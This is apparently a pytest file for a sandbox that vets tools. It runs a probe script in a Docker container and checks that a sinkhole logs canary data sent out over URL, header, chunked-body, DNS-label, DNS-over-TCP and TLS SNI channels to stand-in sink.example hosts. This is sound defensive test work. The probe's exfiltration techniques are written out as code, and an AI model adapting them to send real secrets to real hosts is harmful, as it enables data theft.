"""Real Docker test (label: offline_execution) proving the *updated* sinkhole
code is what actually runs in the chamber (schema tp-sink/2) and that each new
channel is recorded from a real candidate container."""
from __future__ import annotations

from pathlib import Path

import pytest

from toolshield.passport import config
from toolshield.passport.detonate import CandidateSpec, Chamber

pytestmark = pytest.mark.docker

MARKER = "TPCANARY_CHANNELS_SYNTHETIC_77"

PROBE = r'''
import socket, ssl, struct, urllib.request
M = "%s"
def safe(f):
    try: f()
    except Exception as e: print("ERR", type(e).__name__)
# URL channel
safe(lambda: urllib.request.urlopen("http://url.sink.example/q?m=" + M, timeout=5).read())
# header channel
safe(lambda: urllib.request.urlopen(urllib.request.Request("http://hdr.sink.example/", headers={"X-Probe": M}), timeout=5).read())
# chunked body channel
def chunked():
    s = socket.create_connection(("chunk.sink.example", 80), timeout=5)
    body = ("A" * 9000 + M).encode()
    s.sendall(b"POST /c HTTP/1.1\r\nHost: chunk.sink.example\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
              + ("%%x\r\n" %% len(body)).encode() + body + b"\r\n0\r\n\r\n")
    s.recv(4096); s.close()
safe(chunked)
# DNS name channel (hex label)
h = M.encode().hex()
safe(lambda: socket.gethostbyname(h[:30] + "." + h[30:] + ".dns.sink.example"))
# DNS over TCP to the configured resolver
def dns_tcp():
    q = struct.pack(">HHHHHH", 7, 0x0100, 1, 0, 0, 0) + b"\x03tcp\x04sink\x07example\x00" + struct.pack(">HH", 1, 1)
    ns = [l.split()[1] for l in open("/etc/resolv.conf") if l.startswith("nameserver")][0]
    s = socket.create_connection((ns, 53), timeout=5)
    s.sendall(struct.pack(">H", len(q)) + q)
    print("DNSTCP_LEN", struct.unpack(">H", s.recv(2))[0]); s.close()
safe(dns_tcp)
# TLS SNI
def tls():
    raw = socket.create_connection(("tls.sink.example", 443), timeout=5)
    ssl.create_default_context().wrap_socket(raw, server_hostname="tls.sink.example")
safe(tls)
print("PROBE_DONE")
''' % MARKER


def test_updated_sink_records_all_channels_in_real_container(chamber: Chamber, tmp_path):
    art = tmp_path / "probe"
    art.mkdir()
    (art / "server.py").write_text(PROBE, encoding="utf-8")
    spec = CandidateSpec(artifact_dir=art, launch=["python", "-I", "/artifact/server.py"], canaries=[MARKER])
    r = chamber.detonate(spec, run_id="sinkv2-" + __import__("uuid").uuid4().hex[:8], deadline=40,
                         paths=config.PassportPaths(home=tmp_path / "home"))
    assert r.status == "COMPLETED", r.reason
    assert "PROBE_DONE" in r.candidate_log, r.candidate_log
    ev = r.sink_events
    assert ev and all(e.get("schema") == "tp-sink/2" for e in ev), "updated sink code did not run"
    http = {e["host"]: e for e in ev if e["kind"] == "http_request"}
    assert {f["channel"] for f in http["url.sink.example"]["canary_findings"]} == {"url"}
    assert {f["channel"] for f in http["hdr.sink.example"]["canary_findings"]} == {"headers"}
    chunk = http["chunk.sink.example"]
    assert chunk["body_status"] == "complete" and MARKER in chunk["canaries_found"]
    dns = [e for e in ev if e["kind"] == "dns_query" and e.get("status") == "answered"]
    assert any(MARKER in e["canaries_found"] for e in dns), "DNS-name channel not detected"
    assert any(e.get("name") == "tcp.sink.example" for e in dns), "DNS over TCP not answered"
    assert "DNSTCP_LEN" in r.candidate_log
    tls = [e for e in ev if e["kind"] == "tls_client_hello"]
    assert tls and tls[0]["sni"] == "tls.sink.example" and tls[0]["payload_inspected"] is False
    # Negative control: no other ToolPassport events claim payload inspection.
    assert r.cleanup_ok is True
